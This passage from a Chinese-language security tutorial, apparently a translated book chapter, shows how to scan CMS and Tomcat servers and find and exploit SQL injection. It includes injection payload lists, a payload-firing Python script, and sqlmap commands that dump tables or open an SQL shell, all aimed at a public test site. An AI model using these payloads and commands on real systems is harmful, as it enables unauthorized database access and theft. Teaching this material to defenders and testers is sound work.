[I] X-Content-Security-Policy: Not Enforced
[I] X-Content-Type-Options: Not Enforced
[L] Robots.txt Found: http://www.wordpress.com/robots.txt
[I] CMS Detection: WordPress
[I] WordPress Theme: h4
```

## Vulnx 作为 CMS 扫描器

**Vulnx** (https://github.com/anouarbensaad/vulnx) 是一款智能的自动 Shell 注入工具，能够检测并利用多种类型 CMS（如 WordPress、Joomla 和 Drupal）中的漏洞。

我们可以使用以下命令下载该工具并赋予其执行权限：

```
$ git clone https://github.com/anouarbensaad/vulnx
$ chmod 755 -R vulnx
```

与其他所有工具不同，Vulnx 并非手动注入 Shell，而是通过分析目标网站，使用搜索语法（dorks）来检查是否存在漏洞。

```
$ python vulnx.py -h
usage: vulnx.py [-h] [-u URL] [-D DORKS] [-o OUTPUT] [-n NUMBERPAGE] [-i INPUT_FILE] [-l {wordpress,prestashop,joomla,lokomedia,drupal,all}]
                [-p SCANPORTS] [-e] [--it] [--cms] [-w] [-d] [--dns]

OPTIONS:
  -h, --help            show this help message and exit
  -u URL, --url URL     url target to scan
  -D DORKS, --dorks DORKS
                        search webs with dorks
  -o OUTPUT, --output OUTPUT
                        specify output directory
  -n NUMBERPAGE, --number-pages NUMBERPAGE
                        search dorks number page limit
  -i INPUT_FILE, --input INPUT_FILE
                        specify input file of domains to scan
  -l {wordpress,prestashop,joomla,lokomedia,drupal,all}, --dork-list {wordpress,prestashop,joomla,lokomedia,drupal,all}
                        list names of dorks exploits
  -p SCANPORTS, --ports SCANPORTS
                        ports to scan
  -e, --exploit         searching vulnerability & run exploits
  --it                  interactive mode.
  --cms                 search cms info[themes,plugins,user,version..]
  -w, --web-info        web informations gathering
  -d, --domain-info     subdomains informations gathering
  --dns                 dns informations gatherings
```

使用以下命令，我们可以获取信息并扫描一个网站。

```
$ python vulnx.py --cms -w -d --exploit -u <domain>
```

现在我们已经分析了用于发现 CMS Web 应用程序漏洞的主要工具，接下来我们将探讨如何发现 Tomcat 服务器应用程序中的漏洞。

## 发现 Tomcat 服务器应用程序中的漏洞

在本节中，我们将学习如何安装 Apache Tomcat 服务器，并使用 ApacheTomcatScanner 工具测试服务器的安装情况。

## 安装 Tomcat 服务器

Apache Tomcat 是一个 Servlet 容器，用作 Java Servlet 和 Java Server Pages (JSP) 技术的参考实现。首先，我们验证计算机上是否已安装 Java。

```
$ java -version
openjdk version "11.0.15" 2022-04-19
OpenJDK Runtime Environment (build 11.0.15+10)
OpenJDK 64-Bit Server VM (build 11.0.15+10, mixed mode)
```

获取 JDK 后，您可以从项目官方网站 https://tomcat.apache.org/download-10.cgi 下载最新版本。现在，您可以使用以下命令解压下载的 Tomcat：

```
$ tar xvzf apache-tomcat-10.0.27.tar.gz
```

现在，您可以通过执行位于上一步从 tar.gz 文件解压创建的文件夹中的以下脚本来启动 Tomcat 服务器。

```
$ ./startup.sh
Using CATALINA_BASE:   /home/linux/Downloads/apache-tomcat-10.0.27
Using CATALINA_HOME:   /home/linux/Downloads/apache-tomcat-10.0.27
Using CATALINA_TMPDIR: /home/linux/Downloads/apache-tomcat-10.0.27/temp
Using JRE_HOME:        /usr
Using CLASSPATH:       /home/linux/Downloads/apache-tomcat-10.0.27/bin/bootstrap.jar:/home/linux/Downloads/apache-tomcat-10.0.27/bin/tomcat-juli.jar
Using CATALINA_OPTS:
Tomcat started.
```

您可以观察到 Tomcat 服务器已经启动。之后，您可以使用浏览器通过 http://localhost:8080 地址访问 Tomcat 的 Web 界面。

## 使用 ApacheTomcatScanner 测试 Tomcat 服务器

服务器安装完成后，我们可以使用 ApacheTomcatScanner 等工具来分析服务器的安全性。这是一个用于扫描 Apache Tomcat 服务器漏洞的 Python 脚本。您可以从 GitHub 仓库下载源代码：https://github.com/p0dalirius/ApacheTomcatScanner。此外，您也可以使用以下命令从 PyPI 安装它：

```
$ python3 -m pip install apachetomcatscanner
```

使用 -h 选项，我们可以查看该工具提供的选项。

```
$ python ApacheTomcatScanner.py -h
Apache Tomcat Scanner v2.3.2 - by @podalirius_
usage: ApacheTomcatScanner.py [-h] [-v] [--debug] [-C] [-T THREADS] [-s]
                              [--only-http] [--only-https] [--no-check-certificate] [--xlsx XLSX]
                              [--json JSON] [-PI PROXY_IP] [-PP PROXY_PORT] [-rt REQUEST_TIMEOUT]
                              [-tf TARGETS_FILE]
                              [-tt TARGET] [-tp TARGET_PORTS] [-ad AUTH_DOMAIN]
                              [-ai AUTH_DC_IP] [-au AUTH_USER] [-ap AUTH_PASSWORD]
                              [-ah AUTH_HASH]
A python script to scan for Apache Tomcat server vulnerabilities.
optional arguments:
  -h, --help            show this help message and exit
  -v, --verbose         Verbose mode. (default: False)
  --debug               Debug mode, for huge verbosity. (default: False)
  -C, --list-cves       List CVE ids affecting each version found. (default: False)
  -T THREADS, --threads THREADS
                        Number of threads (default: 5)
  -s, --servers-only    If querying ActiveDirectory, only get servers and not all computer objects. (default: False)
  --only-http           Scan only with HTTP scheme. (default: False, scanning with both HTTP and HTTPs)
  --only-https          Scan only with HTTPs scheme. (default: False, scanning with both HTTP and HTTPs)
```

接下来，我们可以执行该脚本，它允许我们分析 Tomcat 服务器的安全性，并可通过 --list-cves 选项列出 CVE：

```
$ python ApacheTomcatScanner.py -v -tt 127.0.0.1 -tp 8080 --list-cves
Apache Tomcat Scanner v3.0 - by @podalirius_
[+] Targeting 1 ports on 1 targets
[+] Searching for Apache Tomcats servers on specified targets ...
[2023/02/21 22h18m53s] Status (0/1) 0.00 % | Rate 0 tests/s [>]
[Apache Tomcat/10.0.27] on 127.0.0.1:8080 (manager:accessible)
| Valid user: both | password:tomcat | Default account in configuration, with roles="tomcat,role1"
| Valid user: role1 | password:tomcat | Default account in configuration, with roles="role1"
[+] All done!
```

在脚本执行的输出中，我们看到它如何检测 Apache Tomcat 服务器的版本，并且当管理器可用时，它可以获取用于访问服务器的默认用户名和密码。此时，建议检查位于路径 apache-tomcat-10.0.27/conf 下的服务器配置，并修改默认的用户名和密码，以避免服务器暴露给潜在的攻击者。

我们将继续使用其他工具和技术来查找存在漏洞的 Tomcat 服务器。

## 在 Censys 搜索引擎中查找存在漏洞的 Tomcat 服务器

我们获取 Tomcat 等服务器漏洞最快的方法之一是使用 CVE 漏洞数据库。使用以下服务，我们可以搜索影响该服务器的漏洞：

https://cve.mitre.org/cgi-bin/cvekey.cgi?keyword=apache+tomcat

![](img/94718076aff7986b25e38f5571b77c9e_407_0.png)

如前一截图所示，**CVE-2022-45143** 是一个影响特定版本 Apache Tomcat servlet 容器的安全漏洞。该漏洞与 Tomcat 容器中 JsonErrorReportValve 类处理 JSON 数据的方式有关。攻击者可以通过向存在漏洞的 Tomcat 服务器发送精心构造的 JSON 请求来利用此漏洞。

这可能允许攻击者在服务器上执行任意代码，从而可能导致系统被完全攻陷。此漏洞影响 Apache Tomcat 版本 8.5.83、9.0.40 至 9.0.68 以及 10.1.0-M1 至 10.1.1。您可以从 NVD 数据库获取有关此漏洞的更多信息：https://nvd.nist.gov/vuln/detail/CVE-2022-45143。

我们也可以使用 Censys 搜索引擎 (https://search.censys.io)，它允许我们执行搜索以获取有关我们可以在互联网上找到的主机和服务器的信息。例如，我们可以使用此工具来识别可能易受攻击的 Tomcat 服务器。

如果我们执行 **Apache Tomcat 8.5.83** 查询，Censys 服务将返回以下结果，其中我们可以重点关注 **Hosts** 部分：

![](img/94718076aff7986b25e38f5571b77c9e_408_0.png)

*图 10.5：Apache Tomcat 查询的 Censys 结果*

一旦我们搜索到具有此版本 Apache Tomcat 的机器，我们就可以使用 nmap 和 Python 来检查此服务器是否存在我们能找到的任何最关键漏洞。

## 使用 Nmap 端口扫描器扫描漏洞

Nmap 提供了一个特定的脚本，可以很好地检测易受攻击的服务器。该脚本可在以下仓库中找到：https://github.com/vulnersCom/nmap-vulners。源代码位于 https://github.com/vulnersCom/nmap-vulners/blob/master/vulners.nse。

您可以在端口 8080 上执行以下命令来发现 Tomcat 服务器中的漏洞：

```bash
$ nmap -sV --script=vulners -v -p 8080 -oX results.xml <ip_address>
```

您只需添加目标站点的 IP 地址。如果您分析的目标易受特定 CVE 的影响，您将看到以下输出：

```
PORT     STATE SERVICE VERSION
8080/tcp open  http    Apache Tomcat 8.5.83
```

```
| vulners:
|     cpe:/a:apache:tomcat:8.5.83:
|         TOMCAT:0DBA25EA40A6FEBF5FD9039D7F60718E  10.0  https://vulners.com/tomcat/TOMCAT:0DBA25EA40A6FEBF5FD9039D7F60718E
|         SSV:92553  10.0  https://vulners.com/seebug/SSV:92553
*EXPLOIT*
|         TOMCAT:E4520A0C2F785FBF22985309FA3E3B08  9.3  https://vulners.com/tomcat/TOMCAT:E4520A0C2F785FBF22985309FA3E3B08
|         PACKETSTORM:153506  9.3  https://vulners.com/packetstorm/PACKETSTORM:153506  *EXPLOIT*
....
|         MSF:EXPLOIT-WINDOWS-HTTP-TOMCAT_CGI_CMDLINEARGS-0.0  https://vulners.com/metasploit/MSF:EXPLOIT-WINDOWS-HTTP-TOMCAT_CGI_CMDLINEARGS-0.0  *EXPLOIT*
|         CVE-2022-45143  0.0  https://vulners.com/cve/CVE-2022-45143
|_        CVE-2022-42252  0.0  https://vulners.com/cve/CVE-2022-42252
```

上述命令生成一个名为 results.xml 的文件，其中包含执行输出。一旦我们执行了上述命令，我们就可以处理生成的 results.xml 文件，其中包含检测到的那些漏洞。对于此任务，我们可以使用 python-libnmap 模块 (https://pypi.org/project/python-libnmap)，它允许我们处理 results.xml 文件并获取每个已分析服务的输出。我们可以使用以下命令安装此模块：

```bash
$ pip install python-libnmap
```

安装此模块后，我们可以使用以下脚本自动化获取漏洞的过程。您可以在 nmap_parser.py 文件中找到以下代码：

```python
from libnmap.parser import NmapParser
p = NmapParser.parse_fromfile("results.xml")
for host in p.hosts:
    for svc in host.services:
        for script in svc.scripts_results:
            output = script.get("output")
            print(output)
```

执行上述命令后，在输出中，我们可以看到对发现的漏洞和利用的引用。

```
$ python nmap_parser.py
    cpe:/a:apache:tomcat:8.5.83:
        TOMCAT:0DBA25EA40A6FEBF5FD9039D7F60718E  10.0    https://vulners.com/tomcat/TOMCAT:0DBA25EA40A6FEBF5FD9039D7F60718E
        SSV:92553  10.0    https://vulners.com/seebug/SSV:92553
*EXPLOIT*
        TOMCAT:E4520A0C2F785FBF22985309FA3E3B08  9.3     https://vulners.com/tomcat/TOMCAT:E4520A0C2F785FBF22985309FA3E3B08
        PACKETSTORM:153506  9.3     https://vulners.com/packetstorm/PACKETSTORM:153506  *EXPLOIT*
        F3523D8D-36CF-530B-85DD-013275F7D552  9.3     https://vulners.com/githubexploit/F3523D8D-36CF-530B-85DD-013275F7D552  *EXPLOIT*
        EDB-ID:47073  9.3     https://vulners.com/exploitdb/EDB-ID:47073  *EXPLOIT*
        DB8D8364-06FB-55E8-934E-C013B00821B5  9.3     https://vulners.com/githubexploit/DB8D8364-06FB-55E8-934E-C013B00821B5  *EXPLOIT*
        C9BC03B4-078B-5F3C-815A-98E0F8AAA33B  9.3     https://vulners.com/githubexploit/C9BC03B4-078B-5F3C-815A-98E0F8AAA33B  *EXPLOIT*
        3A26C086-A741-585B-8FA9-F90780E2CA16  9.3     https://vulners.com/githubexploit/3A26C086-A741-585B-8FA9-F90780E2CA16  *EXPLOIT*
        24B7AC9D-6C5E-545B-97E4-F20711FFCF8F  9.3     https://vulners.com/githubexploit/24B7AC9D-6C5E-545B-97E4-F20711FFCF8F  *EXPLOIT*
        1337DAY-ID-32925  9.3     https://vulners.com/zdt/1337DAY-ID-32925  *EXPLOIT*
        TOMCAT:7E8B1837DB1B24489FB7CEAE24C18E30  7.8     https://vulners.com/tomcat/TOMCAT:7E8B1837DB1B24489FB7CEAE24C18E30
```

现在我们已经分析了发现 Tomcat 服务器漏洞的主要工具，我们将回顾如何使用 Python 工具（如 sqlmap）来发现 SQL 漏洞。

## 使用 Python 工具发现 SQL 漏洞

在本节中，我们将学习如何使用 sqlmap 渗透测试工具作为自动化工具来测试网站是否容易受到 SQL 注入攻击，该工具用于查找和利用将值注入查询参数的 SQL 注入漏洞。

## SQL 注入简介

在定义 SQL 注入攻击之前，了解其起源很重要。SQL 是一种声明性数据库访问语言，允许查询、插入和修改信息。其简单性使得 SQL 成为当今使用最广泛的数据库访问语言。SQL 注入攻击的背景如下：

1.  应用程序使用 SQL 查询数据库。
2.  应用程序从未知来源接收数据。
3.  应用程序动态执行对数据库的查询。

当客户端请求中的值未经事先清理就用于 SQL 查询中时，就会发生 **SQL 注入** 攻击。如果我们作为 Web 开发人员工作，并且不在代码中验证输入，而是依赖用户提供的数据，攻击者就可以从数据库中提取信息、篡改数据或控制服务器。

当用户输入作为命令或查询的一部分发送给解释器，并欺骗解释器执行不需要的命令并提供对未授权数据的访问时，就会发生注入。

SQL 注入攻击是由于对查询接收的数据管理不善而实现的。这种攻击的根源在于系统将接收到的数据解释为可执行代码的能力。让我们想象一个使用 MySQL 数据库的 PHP 身份验证系统，用户提交用户名和密码。应用程序接收这两个参数并执行以下 SQL 查询：

```sql
SELECT count(*) FROM users WHERE user='$user' AND password='$password';
```

其中 '$user' 和 '$password' 是用户发送的数据。上述查询将验证数据库中的用户和密码，并检查上述查询是否返回大于零的数字（该查询计算 users 表中满足 WHERE 条件的所有行）。让我们想象一个恶意用户发送 $user='user' 和 $password=' ' OR '1'='1。查询将如下所示：

```sql
SELECT count(*) FROM users WHERE user='user' AND password=' ' OR '1'='1';
```

SQL 解释器解析上述语句，其中有两个条件由 OR 子句分隔。第一个条件将不会满足，但第二个条件将始终满足（1=1）。此时，此查询将返回表中的用户数量，因为条件在所有行中都满足。由于数字大于 0，攻击者将能够访问系统。

通过这种方式，SQL注入漏洞允许攻击者修改SQL查询的结构，从而实现数据窃取或操纵现有数据。接下来，我们将继续探讨识别易受SQL注入攻击网站的技术和工具。

## 识别易受SQL注入攻击的网站

识别存在SQL注入漏洞网站的一个简单方法是在URL中添加一些字符，例如引号、逗号或句点。例如，如果你发现一个使用PHP的网站URL，其中包含一个用于特定搜索的参数，你可以尝试在该参数中添加特殊字符。

如果你观察 `http://testphp.vulnweb.com/listproducts.php?cat=1` 这个URL，我们会获取所有产品，而不仅仅是具有特定ID的产品。这可能表明 `cat` 参数可能容易受到SQL注入攻击，攻击者可能能够使用特定工具获取数据库中的信息。

为了检查一个网站是否易受攻击，我们可以通过添加某些字符来操纵页面的URL，这些字符可能导致数据库返回错误。

检查网站是否易受攻击的一个简单测试是将GET请求参数中的值替换为字符 `'`。例如，当我们尝试使用攻击向量 `' or 1=1 --` 通过易受攻击的参数时，以下URL会返回与数据库相关的错误：`http://testphp.vulnweb.com/listproducts.php?cat=%22%20or%201=1--`。

![](img/94718076aff7986b25e38f5571b77c9e_412_0.png)

使用Python，我们可以构建一个脚本，从 `sql-attack-vector.txt` 文本文件中读取可能的SQL攻击向量，并检查由于注入特定字符串而产生的输出。你可以在 `sql_injection` 文件夹中的 `sql-attack-vector.txt` 文件中看到最常用的SQL注入攻击向量：

```
" or "a"="a
" or "x"="x
" or 0=0 #
" or 0=0 --
" or 1=1 or ""=""
" or 1=1--
'' or 1 --''
") or ("a"="a
```

你可以在FuzzDB项目的GitHub仓库中找到一个类似的文件示例，其中包含特定的SQL注入有效载荷：https://github.com/fuzzdb-project/fuzzdb/tree/master/attack/sql-injection。

以下脚本的目的是从一个我们识别出易受攻击参数的URL开始，并将原始URL与这些攻击向量组合起来。你可以在 `sql_injection` 文件夹中的 `testing_url_sql_injection.py` 文件中找到以下代码：

```
import requests
url = "http://testphp.vulnweb.com/listproducts.php?cat="
sql_payloads = []
with open('sql-attack-vector.txt', 'r') as filehandle:
    for line in filehandle:
        sql_payload = line[:-1]
        sql_payloads.append(sql_payload)
for payload in sql_payloads:
    print ("Testing "+ url + payload)
    response = requests.post(url+payload)
    if "mysql" in response.text.lower():
        print("Injectable MySQL detected,attack string: "+payload)
    elif "native client" in response.text.lower():
        print("Injectable MSSQL detected,attack string: "+payload)
    elif "syntax error" in response.text.lower():
        print("Injectable PostGRES detected,attack string: "+payload)
    elif "ORA" in response.text.lower():
        print("Injectable Oracle database detected,attack string: "+payload)
    else:
        print("Payload ",payload," not injectable")
```

在前面的脚本中，我们打开一个包含SQL注入有效载荷的文件，并将这些有效载荷保存在 `sql_payloads` 数组中。通过在URL参数中使用有效载荷，我们可以检查响应中是否存在特定字符串来验证此漏洞：

```
$ python3 test_url_sql_injection.py
Testing http://testphp.vulnweb.com/listproducts.php?cat=' or 'a'='a
Injectable MySQL detected,attack string: ' or 'a'='a
Testing http://testphp.vulnweb.com/listproducts.php?cat=' or 'x'='x
Injectable MySQL detected,attack string: ' or 'x'='x
Testing http://testphp.vulnweb.com/listproducts.php?cat=' or 0=0 #
Injectable MySQL detected,attack string: ' or 0=0 #
Testing http://testphp.vulnweb.com/listproducts.php?cat=' or 0=0 --
Injectable MySQL detected,attack string: ' or 0=0 --
...
```

执行前面的脚本时，我们可以看到 `cat` 参数容易受到多种向量攻击。评估网站SQL注入漏洞最常用的工具之一是sqlmap。这是一个自动化识别和利用不同关系型数据库（包括SQL Server、MySQL、Oracle和PostgreSQL）中这些漏洞的工具。

## 介绍sqlmap

sqlmap (https://sqlmap.org) 是一个用Python开发的工具，用于自动化SQL注入攻击。其目标是检测和利用Web应用程序中存在的漏洞。一旦检测到一个或多个可能的注入点，用户可以选择不同的选项，其中我们可以重点提到获取用户、模式、表、密码哈希、权限、执行自定义查询，甚至获取交互式shell。

该工具能够使用多种技术检测SQL注入漏洞，包括基于布尔的盲注、基于时间的盲注、基于UNION查询的注入和堆叠查询。此外，如果检测到漏洞，它能够攻击服务器以发现表名、下载数据库并自动执行SQL查询。一旦在目标主机上检测到SQL注入，你可以从一组选项中进行选择：

- 执行广泛的后端DBMS指纹识别
- 检索DBMS会话用户和数据库
- 枚举用户、密码哈希、权限和数据库
- 转储整个DBMS表/列或用户特定的DBMS表/列
- 运行自定义SQL语句

sqlmap预装在一些面向安全任务的Linux发行版中，例如Kali Linux (https://www.kali.org)，这是大多数安全审计员和渗透测试人员首选的发行版之一。你也可以使用以下命令在其他基于Debian的发行版上安装sqlmap：

```
$ sudo apt-get install sqlmap
```

另一种安装方式是从项目的GitHub仓库下载源代码：https://github.com/sqlmapproject/sqlmap。我们将首先查看sqlmap的帮助功能，以便更好地理解其特性。你可以使用 `-h` 选项查看可以传递给 `sqlmap.py` 脚本的参数集：

```
$ sqlmap -h
Usage: python sqlmap.py [options]
Options:
  -h, --help            Show basic help message and exit
  -hh                   Show advanced help message and exit
  --version             Show program's version number and exit
  -v VERBOSE            Verbosity level: 0-6 (default 1)

Target:
  At least one of these options has to be provided to define the
  target(s)
  -u URL, --url=URL     Target URL (e.g. "http://www.site.com/vuln.php?id=1")
  -g GOOGLEDORK         Process Google dork results as target URLs

Injection:
  These options can be used to specify which parameters to test for,
  provide custom injection payloads and optional tampering scripts
  -p TESTPARAMETER      Testable parameter(s)
  --dbms=DBMS           Force back-end DBMS to provided value

Detection:
  These options can be used to customize the detection phase
  --level=LEVEL         Level of tests to perform (1-5, default 1)
  --risk=RISK           Risk of tests to perform (1-3, default 1)

Techniques:
  These options can be used to tweak testing of specific SQL injection
  techniques
  --technique=TECH..    SQL injection techniques to use (default "BEUSTQ")

Enumeration:
  These options can be used to enumerate the back-end database
  management system information, structure and data contained in the
  tables

  -a, --all            Retrieve everything
  -b, --banner         Retrieve DBMS banner
  --current-user       Retrieve DBMS current user
  --current-db         Retrieve DBMS current database
  --passwords          Enumerate DBMS users password hashes
  --tables             Enumerate DBMS database tables
  --columns            Enumerate DBMS database table columns
  --schema             Enumerate DBMS schema
  --dump               Dump DBMS database table entries
  --dump-all           Dump all DBMS databases tables entries
  -D DB                DBMS database to enumerate
  -T TBL               DBMS database table(s) to enumerate
  -C COL               DBMS database table column(s) to enumerate
```

接下来，我们将介绍如何使用sqlmap来测试和利用SQL注入。

## 使用sqlmap测试网站是否存在SQL注入漏洞

为了获取有关易受SQL注入攻击数据库的所有信息，我们将分析可以使用sqlmap执行的主要命令。

首先，我们使用 `-u` 参数输入我们要分析的网站URL。对于此任务，我们可以使用以下命令：

```
$ sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1"
```

执行前面的命令后，我们可以看到 `cat` 参数是易受攻击的。这是该命令的部分输出：

```
GET parameter 'cat' is vulnerable. Do you want to keep testing the others
(if any)? [y/N] y
sqlmap identified the following injection point(s) with a total of 49
HTTP(s) requests:
---

Parameter: cat (GET)
    Type: boolean-based blind
```

标题：基于AND布尔的盲注 - WHERE或HAVING子句
载荷：cat=1 AND 8568=8568
类型：基于错误的注入

标题：MySQL >= 5.6 基于错误的注入 - WHERE, HAVING, ORDER BY或GROUP BY子句 (GTID_SUBSET)
载荷：cat=1 AND GTID_SUBSET(CONCAT(0x7170627a71,(SELECT (ELT(6133=6133,1))),0x717a6b6271),6133)
类型：基于时间的盲注

标题：MySQL >= 5.0.12 基于时间的盲注 (查询SLEEP)
载荷：cat=1 AND (SELECT 8807 FROM (SELECT(SLEEP(5)))UYui)
类型：UNION查询

标题：通用UNION查询 (NULL) - 11列
载荷：cat=1 UNION ALL SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,CONCAT(0x7170627a71,0x765a764e424174684577707053714d547a746863767575457942486a6d7a4a7a777a7869644b63,0x717a6b6271),NULL--

扫描URL后，下一步是列出有关现有数据库的信息。我们可以对显示现有数据库的URL执行基本攻击。在此测试中，我们将对带有参数（?id=X）的URL使用标准的HTTP GET请求。这将针对id参数测试不同的SQL注入方法。为此任务，我们可以使用`--dbs`选项：

```
$ sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --dbs
```

通过执行上述命令，我们可以检索到关于`acuart`和`information_schema`数据库的信息。这是上述命令的部分输出：

```
[20:39:20] [INFO] the back-end DBMS is MySQL
web application technology: Nginx, PHP 5.3.10
back-end DBMS: MySQL >= 5.0
[20:39:20] [INFO] fetching database names
available databases [2]:
[*] acuart
[*] information_schema
```

一旦工具识别出数据库，它就可以询问用户是否要测试其他类型的数据库，或者是否要测试网站上的其他参数以寻找漏洞。

sqlmap也可以被用来利用SQL注入，执行诸如从数据库中提取信息等操作。正如你将在下面的输出中看到的，我们可以继续对目标进行测试，而无需重新测试漏洞。sqlmap利用它已知的关于网站的信息来进一步利用目标数据库。要检索数据，我们只需在上面的命令中添加一个参数。通过添加`--tables`，我们可以尝试检索我们感兴趣的数据库中的所有表。

下一步可以是使用`-D`参数结合数据库名称来列出特定数据库中存在的表的信息。在下面的示例中，我们使用`--tables`选项来访问`information_schema`数据库：

```
$ sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" -D information_schema --tables
```

通过执行上述命令，我们可以检索到`information_schema`数据库中可用的表信息。这是该命令的部分输出：

```
[22:34:44] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: PHP 5.6.40, Nginx 1.19.0
back-end DBMS: MySQL >= 5.6
[22:34:44] [INFO] fetching tables for database: 'information_schema'
Database: information_schema
[79 tables]
+---------------------------------------+
| ADMINISTRABLE_ROLE_AUTHORIZATIONS      |
| APPLICABLE_ROLES                      |
| CHARACTER_SETS                        |
| CHECK_CONSTRAINTS                     |
| COLLATIONS                            |
| COLLATION_CHARACTER_SET_APPLICABILITY |
| COLUMNS                               |
| ...                                   |
```

在前面的示例中，从`information_schema`数据库中恢复了79个表。我们可以继续列出特定表的列信息。为此任务，我们可以使用`-T`选项结合表名来查看特定表的列。同样，我们可以使用`--columns`选项获取列名。

使用以下命令，我们可以获取特定表的列。在这种情况下，我们使用`-T`选项指定表，并使用`--columns`选项指示向我们显示列。

```
$ sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" -D information_schema -T ADMINISTRABLE_ROLE_AUTHORIZATIONS --columns
```

通过执行上述命令，我们可以检索到`administrable_role_authorizations`表中可用的列信息。在此示例中，恢复了9列。这是该命令的部分输出：

```
[23:06:09] [INFO] fetching columns for table 'ADMINISTRABLE_ROLE_AUTHORIZATIONS' in database 'information_schema'
Database: information_schema
Table: ADMINISTRABLE_ROLE_AUTHORIZATIONS
[9 columns]
+------------------+--------------+
| Column           | Type         |
+------------------+--------------+
| USER             | varchar(97)  |
| GRANTEE          | varchar(97)  |
| GRANTEE_HOST     | varchar(256) |
| HOST             | varchar(256) |
| IS_DEFAULT       | varchar(3)   |
| IS_GRANTABLE     | varchar(3)   |
| IS_MANDATORY     | varchar(3)   |
| ROLE_HOST        | varchar(256) |
| ROLE_NAME        | varchar(255) |
+------------------+--------------+
```

类似地，我们可以使用以下命令访问特定表中的所有信息，其中`--dump`查询检索`acuart`数据库中`products`表的所有数据：

```
$ sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" -D acuart -T products --dump
```

通过执行上述命令，我们可以检索到`products`表中可用的记录信息。在此示例中，恢复了三条记录。这是上述命令的部分输出：

```
web server operating system: Linux Ubuntu
web application technology: PHP 5.6.40, Nginx 1.19.0
back-end DBMS: MySQL >= 5.6
[23:14:35] [INFO] fetching columns for table 'products' in database 'acuart'
[23:14:35] [INFO] fetching entries for table 'products' in database 'acuart'
Database: acuart
Table: products
[3 entries]
+----+--------------------------------------------------------------+------+--------------------------------------------------------------+---------------------------+
| id | name                                                         | price| description                                                  | rewritename               |
+----+--------------------------------------------------------------+------+--------------------------------------------------------------+---------------------------+
| 1  | Network Storage D-Link DNS-313 enclosure 1 x SATA            | 359  | NET STORAGE ENCLOSURE SATA DNS-313 D-LINK                    | network-attached-storage-dlink |
| 2  | Web Camera A4Tech PK-335E                                    | 10   | Web Camera A4Tech PK-335E                                    | web-camera-a4tech         |
| 3  | Laser Color Printer HP LaserJet M551dn, A4                   | 812  | Laser Color Printer HP LaserJet M551dn, A4                   | color-printer             |
+----+--------------------------------------------------------------+------+--------------------------------------------------------------+---------------------------+
```

通过执行以下命令，我们可以检索当前数据库中所有表的信息。为此任务，我们可以使用诸如`--tables`和`--columns`之类的标志来获取所有表名和列名：

```
$ sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --tables --columns
```

通过执行以下命令，我们可以获得一个交互式shell，使用SQL查询语言与数据库进行交互：

```
$ sqlmap -u 'http://testphp.vulnweb.com/listproducts.php?cat=1' --sql-shell
```

`-sql-query`参数将执行我们指定的命令/查询。在示例中，由于我们使用的是`SELECT`，它将返回查询的结果。如果是其他命令，例如`UPDATE`或`DELETE`，它将只执行查询并返回受影响的行数。通过这种方式，我们可以实时控制数据库中包含的数据。

## 使用 sqlifinder 扫描 SQL 注入漏洞

sqlifinder (https://github.com/américo/sqlifinder) 是一款工具，其功能是使用 waybackurls、网络爬虫和 SQL 注入载荷来检测 Web 应用程序中基于 GET 的 SQL 注入 (SQLI) 漏洞。你可以使用以下命令安装它：

```
$ sudo apt install git
$ git clone https://github.com/américo/sqlifinder
$ cd sqlifinder
$ pip install -r requirements.txt
```

使用以下命令，我们可以查看该工具提供的选项：

```
$ python sqlifinder.py -h
usage: sqlifinder.py [-h] -d DOMAIN [-s SUBS]

xssfinder - a xss scanner tool

optional arguments:
  -h, --help            show this help message and exit
  -d DOMAIN, --domain DOMAIN
                        Domain name of the target [ex. example.com]
  -s SUBS, --subs SUBS  Set false or true [ex: --subs False]
```

要在目标上执行该工具，只需使用以下命令：

```
$ python sqlifinder.py -d <target>
[INF] Scanning sql injection for http://testphp.vulnweb.com
[sql-injection] http://testphp.vulnweb.com/listproducts.php?cat='
[sql-injection] http://testphp.vulnweb.com/listproducts.php?artist=123&amp;asdf='
[sql-injection] http://testphp.vulnweb.com/categories.php/listproducts.php?cat='
[sql-injection] http://testphp.vulnweb.com/redir.php?r=https://youtube.com/watch?v='
[sql-injection] http://testphp.vulnweb.com/listproducts.php?cat=123&zfdfasdf='
[sql-injection] http://testphp.vulnweb.com:80/artists.php?artist='
[sql-injection] http://testphp.vulnweb.com/listproducts.php?artist='
[sql-injection] http://testphp.vulnweb.com:80/bxss/vuln.php?id='
[sql-injection] http://testphp.vulnweb.com:80/product.php?pic='
[sql-injection] http://testphp.vulnweb.com:80/admin/?C=M;O='
```

在上面的输出中，我们看到了存在漏洞的不同 URL 和网站参数。既然我们已经分析了用于发现 SQL 漏洞的主要工具，如 sqlmap 和 sqlifinder，接下来我们将回顾如何使用 Nmap 端口扫描器来发现 SQL 漏洞。

## 使用 Nmap 端口扫描器扫描 SQL 注入漏洞

Nmap 集成的一个有趣功能是 **Nmap 脚本引擎**，它提供了执行为特定任务开发的脚本的选项，例如检测服务版本和检测漏洞。

Nmap 提供了一个 http-sql-injection 脚本，该脚本能够检测 Web 应用程序中的 SQL 注入。你可以在 Nmap 脚本页面 https://nmap.org/nsedoc/scripts/http-sql-injection.html 上找到该脚本的文档。

![](img/94718076aff7986b25e38f5571b77c9e_423_0.png)

我们可以在 svn.nmap 仓库中查看脚本源代码：https://svn.nmap.org/nmap/scripts/http-sql-injection.nse。在 Linux 操作系统中，默认情况下，nmap 脚本位于 /usr/share/nmap/scripts/ 路径下。你可以执行以下命令来测试 http-sql-injection Nmap 脚本：

```
$ nmap -sV --script=http-sql-injection <ip_address_domain>
```

我们只需要添加目标站点的 IP 地址或域名。如果我们分析的目标存在漏洞，我们将看到以下输出：

```
80/tcp   open  http    nginx 1.4.1
|_http-server-header: nginx/1.4.1
| http-sql-injection:
|   Possible sqli for queries:
|     http://testphp.vulnweb.com/search.php?test=query%27%20OR%20sqlspider
|     http://testphp.vulnweb.com/search.php?test=query%27%20OR%20sqlspider
| http://testphp.vulnweb.com/AJAX/../showimage.php?file=%27%20OR%20sqlspider
| http://testphp.vulnweb.com/search.php?test=query%27%20OR%20sqlspider
```

